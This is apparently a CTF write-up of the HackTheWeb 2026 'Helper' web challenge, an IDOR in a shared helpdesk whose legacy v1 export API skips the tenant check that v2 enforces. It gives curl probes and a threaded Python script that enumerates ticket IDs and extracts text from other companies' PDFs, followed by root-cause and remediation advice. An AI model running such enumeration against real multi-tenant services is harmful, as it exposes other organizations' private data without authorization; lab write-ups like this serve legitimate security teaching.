---
title: "HackTheWeb CTF 2026: Helper (Web, IDOR)"
description: "A legacy API v1 that skips the authorization check the v2 enforces."
date: 2026-12-10 16:50:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, idor, broken-access-control]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Broken Access Control (IDOR) |
| **Difficulty** | Easy (250 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{5c7339c6a4b9288136829a42f083c43b}` |
| **Solved By** | **0xR3v3ng3r** |

---

![Helper: overview](/assets/img/posts/hacktheweb/hacktheweb-helper-01-brief.svg){: .shadow .rounded-10 }


### IDOR / Broken Access Control through a versioned API

**Overview.** Helper is a shared helpdesk: several companies use the same application, and each agent only sees the tickets of *their own* company. I am logged in as an agent of **Northwind Retail**. The briefing is explicit: *"There is more than one way to open a ticket. Look at how each one decides what you are allowed to see."* In other words, there are several paths to read a ticket, and they do not enforce access the same way.

**Reconnaissance.** The root redirects to `/tickets`, which lists my three tickets:

```bash
BASE="https://<instance>.mystery-challenges.webverselabs-pro.com"
curl -s -c cj -b cj "$BASE/tickets" | grep -oE '#[0-9]+|/tickets/[a-f0-9-]+'
# #4023 /tickets/79c9662b-40d5-470f-bab2-6540e87c19a5
# #4022 /tickets/989a2f5f-...
# #4021 /tickets/ab4ee2d7-...
```

Each ticket opens through a **UUID** (`/tickets/<uuid>`), which is not guessable. But the ticket detail page exposes a second path, this one based on the displayed **numeric ID** (`#4023`):

```bash
curl -s -b cj "$BASE/tickets/79c9662b-40d5-470f-bab2-6540e87c19a5" | grep -i export
# <a href="/api/v2/export/4023">Export as PDF (API v2)</a>
```

**Vulnerability analysis.** "API **v2**" implies a **v1** exists. Probing both versions against an ID that is not mine, access control diverges:

```bash
for v in v1 v2; do
  for id in 4021 1001; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -b cj "$BASE/api/$v/export/$id")
    echo "$v/$id -> $code"
  done
done
# v1/4021 -> 200   (my ticket)
# v2/4021 -> 200
# v1/1001 -> 200   <-- ANOTHER company's ticket, accessible!
# v2/1001 -> 403   <-- v2 correctly refuses
```

The **`/api/v2/export/<id>`** route checks that the ticket belongs to my organization (`403` otherwise). The **`/api/v1/export/<id>`** route, still online, performs **no authorization check**: it returns the PDF of any ticket. This is a textbook IDOR, made worse by **API versioning** where the old, insecure version was never retired.

**Exploitation.** Tickets are returned as PDF files (streams compressed with FlateDecode). So I enumerate IDs on `v1`, decompress the streams and search for the flag. The ticket holding the flag belongs to another company (ID `1001`).

```python
import urllib.request, zlib, re, http.cookiejar, concurrent.futures as cf
BASE = "https://<instance>.mystery-challenges.webverselabs-pro.com"

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.open(BASE + "/tickets").read()            # establish the agent session

def pdf_text(pdf):
    out = b""
    for m in re.finditer(rb"stream\r?\n(.*?)\r?\nendstream", pdf, re.S):
        try: out += zlib.decompress(m.group(1))
        except Exception: out += m.group(1)
    return out

def fetch(i):
    try: b = op.open(f"{BASE}/api/v1/export/{i}", timeout=15).read()
    except Exception: return None
    if b[:4] != b"%PDF": return None
    m = re.search(rb"WEBVERSE\{[^}]*\}", pdf_text(b))
    return m.group(0).decode() if m else None

with cf.ThreadPoolExecutor(max_workers=30) as ex:
    for fl in ex.map(fetch, range(1, 1300)):
        if fl:
            print("FLAG:", fl); break
```

**Exploit.** The code above is the full exploit for this challenge (Python standard library only).

**Flag:** `WEBVERSE{5c7339c6a4b9288136829a42f083c43b}`

**The logic behind the flaw.** The root cause is not the numeric ID itself but the absence of an authorization check *at the object level* on one of the access paths. The application was correctly secured on the UUID route and on the API v2, but the API v1, probably the legacy implementation, simply runs `SELECT ... FROM tickets WHERE id = ?` without ever comparing the ticket's organization to the logged-in agent's. This is the perfect illustration of why IDOR tops the OWASP list: a **single** forgotten endpoint is enough to collapse the whole multi-tenant segmentation, and deprecated API versions are exactly the kind of surface that gets forgotten after the main endpoint is "fixed".

**Remediation.** Access control must be enforced server-side, on *every* route and *every* object, at access time: the query must always include the tenant (`WHERE id = ? AND org_id = ?`) and return `404/403` when nothing matches. Ideally this check lives in a single authorization layer (middleware, decorator, org-scoped data-loader) that every path goes through, so that a new endpoint or an old version cannot escape it. Deprecated, unmaintained API versions must be removed or placed behind the same guard as the current one; opaque identifiers (UUIDs) limit enumeration but never replace the authorization check.


![Helper: exploit run](/assets/img/posts/hacktheweb/hacktheweb-helper-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **0xR3v3ng3r***
